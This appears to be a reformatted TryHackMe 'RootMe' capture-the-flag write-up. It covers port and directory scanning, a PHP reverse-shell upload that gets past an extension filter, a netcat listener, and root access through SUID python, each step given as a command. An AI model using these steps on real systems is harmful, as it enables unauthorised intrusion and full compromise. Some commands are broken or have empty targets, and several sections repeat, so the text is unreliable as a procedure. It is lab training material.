# RootMe

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-210E778D7E2B31A0`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/rootme.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/rootme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Start the machine from the TryHackMe room page and connect via VPN or AttackBox. No answer required.

## Concept

Start the machine from the TryHackMe room page and connect via VPN or AttackBox. No answer required.

## Objective

Reproduce the documented solution for RootMe and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Apache version — read it from YOUR machine
- Apache version — read it from YOUR machine (command 2)
- Directory discovery — Gobuster

## Tools

nmap, gobuster, burpsuite, curl, netcat, python, file

## Phases

### analysis: Nmap

Nmap with version detection and default scripts identifies open ports and service versions: Typical results: Port 80 is the primary foothold; SSH is not the intended initial access vector.

```bash
nmap -sC -sV
```

**Expected:** 22/tcp  open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp  open  http    Apache httpd 2.4.29 ((Ubuntu))

### analysis: Apache version — read it from YOUR machine

Do not guess from write-ups. The version can differ between deployments. Run: Or read the HTTP Server header: Example output: Submit only the version number from your scan (e.g. 2.4.41 or 2.4.29 depending on deployment).

```bash
nmap -sV -p 80
```

**Expected:** Server: Apache/2.4.41 (Ubuntu)

### analysis: Apache version — read it from YOUR machine (command 2)

Do not guess from write-ups. The version can differ between deployments. Run: Or read the HTTP Server header: Example output: Submit only the version number from your scan (e.g. 2.4.41 or 2.4.29 depending on deployment).

```bash
curl -sI http:/// | grep -i server
```

**Expected:** Server: Apache/2.4.41 (Ubuntu)

### recon: Directory discovery — Gobuster

Gobuster brute-forces hidden paths on the web root: Notable findings:

```bash
gobuster dir -u http:/// -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

### exploitation: Upload filter bypass

The form at /panel/ blocks plain .php uploads. The server validates file extensions — alternate PHP handlers still parsed by Apache are accepted. Common working extensions: .php5, .phtml, .php3 Other bypass attempts if extension change alone fails: Burp Suite: change Content-Type to image/png (may not work if only extension is checked)

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php5
# Edit $ip and $port (LHOST / LPORT)
```

### exploitation: Reverse shell

Start a listener: Upload via /panel/, then browse the uploaded file: Shell connects as www-data.

```bash
nc -lvnp 1234
```

### exploitation: Reverse shell (command 2)

Start a listener: Upload via /panel/, then browse the uploaded file: Shell connects as www-data.

Documented artifact:
http:///uploads/shell.php5

### flag_recovery: User flag

Submit on TryHackMe (Task 3).

```bash
find / -name user.txt 2>/dev/null
cat /var/www/user.txt
```

### privilege_escalation: SUID enumeration

Search for binaries owned by root with the SUID bit set: Most results are standard system binaries. The unusual entry is /usr/bin/python2.7 (or /usr/bin/python on older instances) — a scripting interpreter should not normally be SUID.

```bash
find / -user root -perm /4000 2>/dev/null
```

### exploitation: Exploit via GTFOBins

Reference: GTFOBins — python (SUID) (Use python instead of python2.7 if that is what your SUID enumeration shows.)* Verify effective root:

```bash
/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

**Expected:** shows.

### exploitation: Exploit via GTFOBins (command 2)

Reference: GTFOBins — python (SUID) (Use python instead of python2.7 if that is what your SUID enumeration shows.)* Verify effective root:

```bash
id
# euid=0(root)
```

**Expected:** shows.

### flag_recovery: Root flag

Submit on TryHackMe (Task 4).

```bash
find / -name root.txt 2>/dev/null
cat /root/root.txt
```

## Lessons Learned

- Classic beginner chain: scan → enumerate → upload shell → SUID python → root.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/rootme.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/rootme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
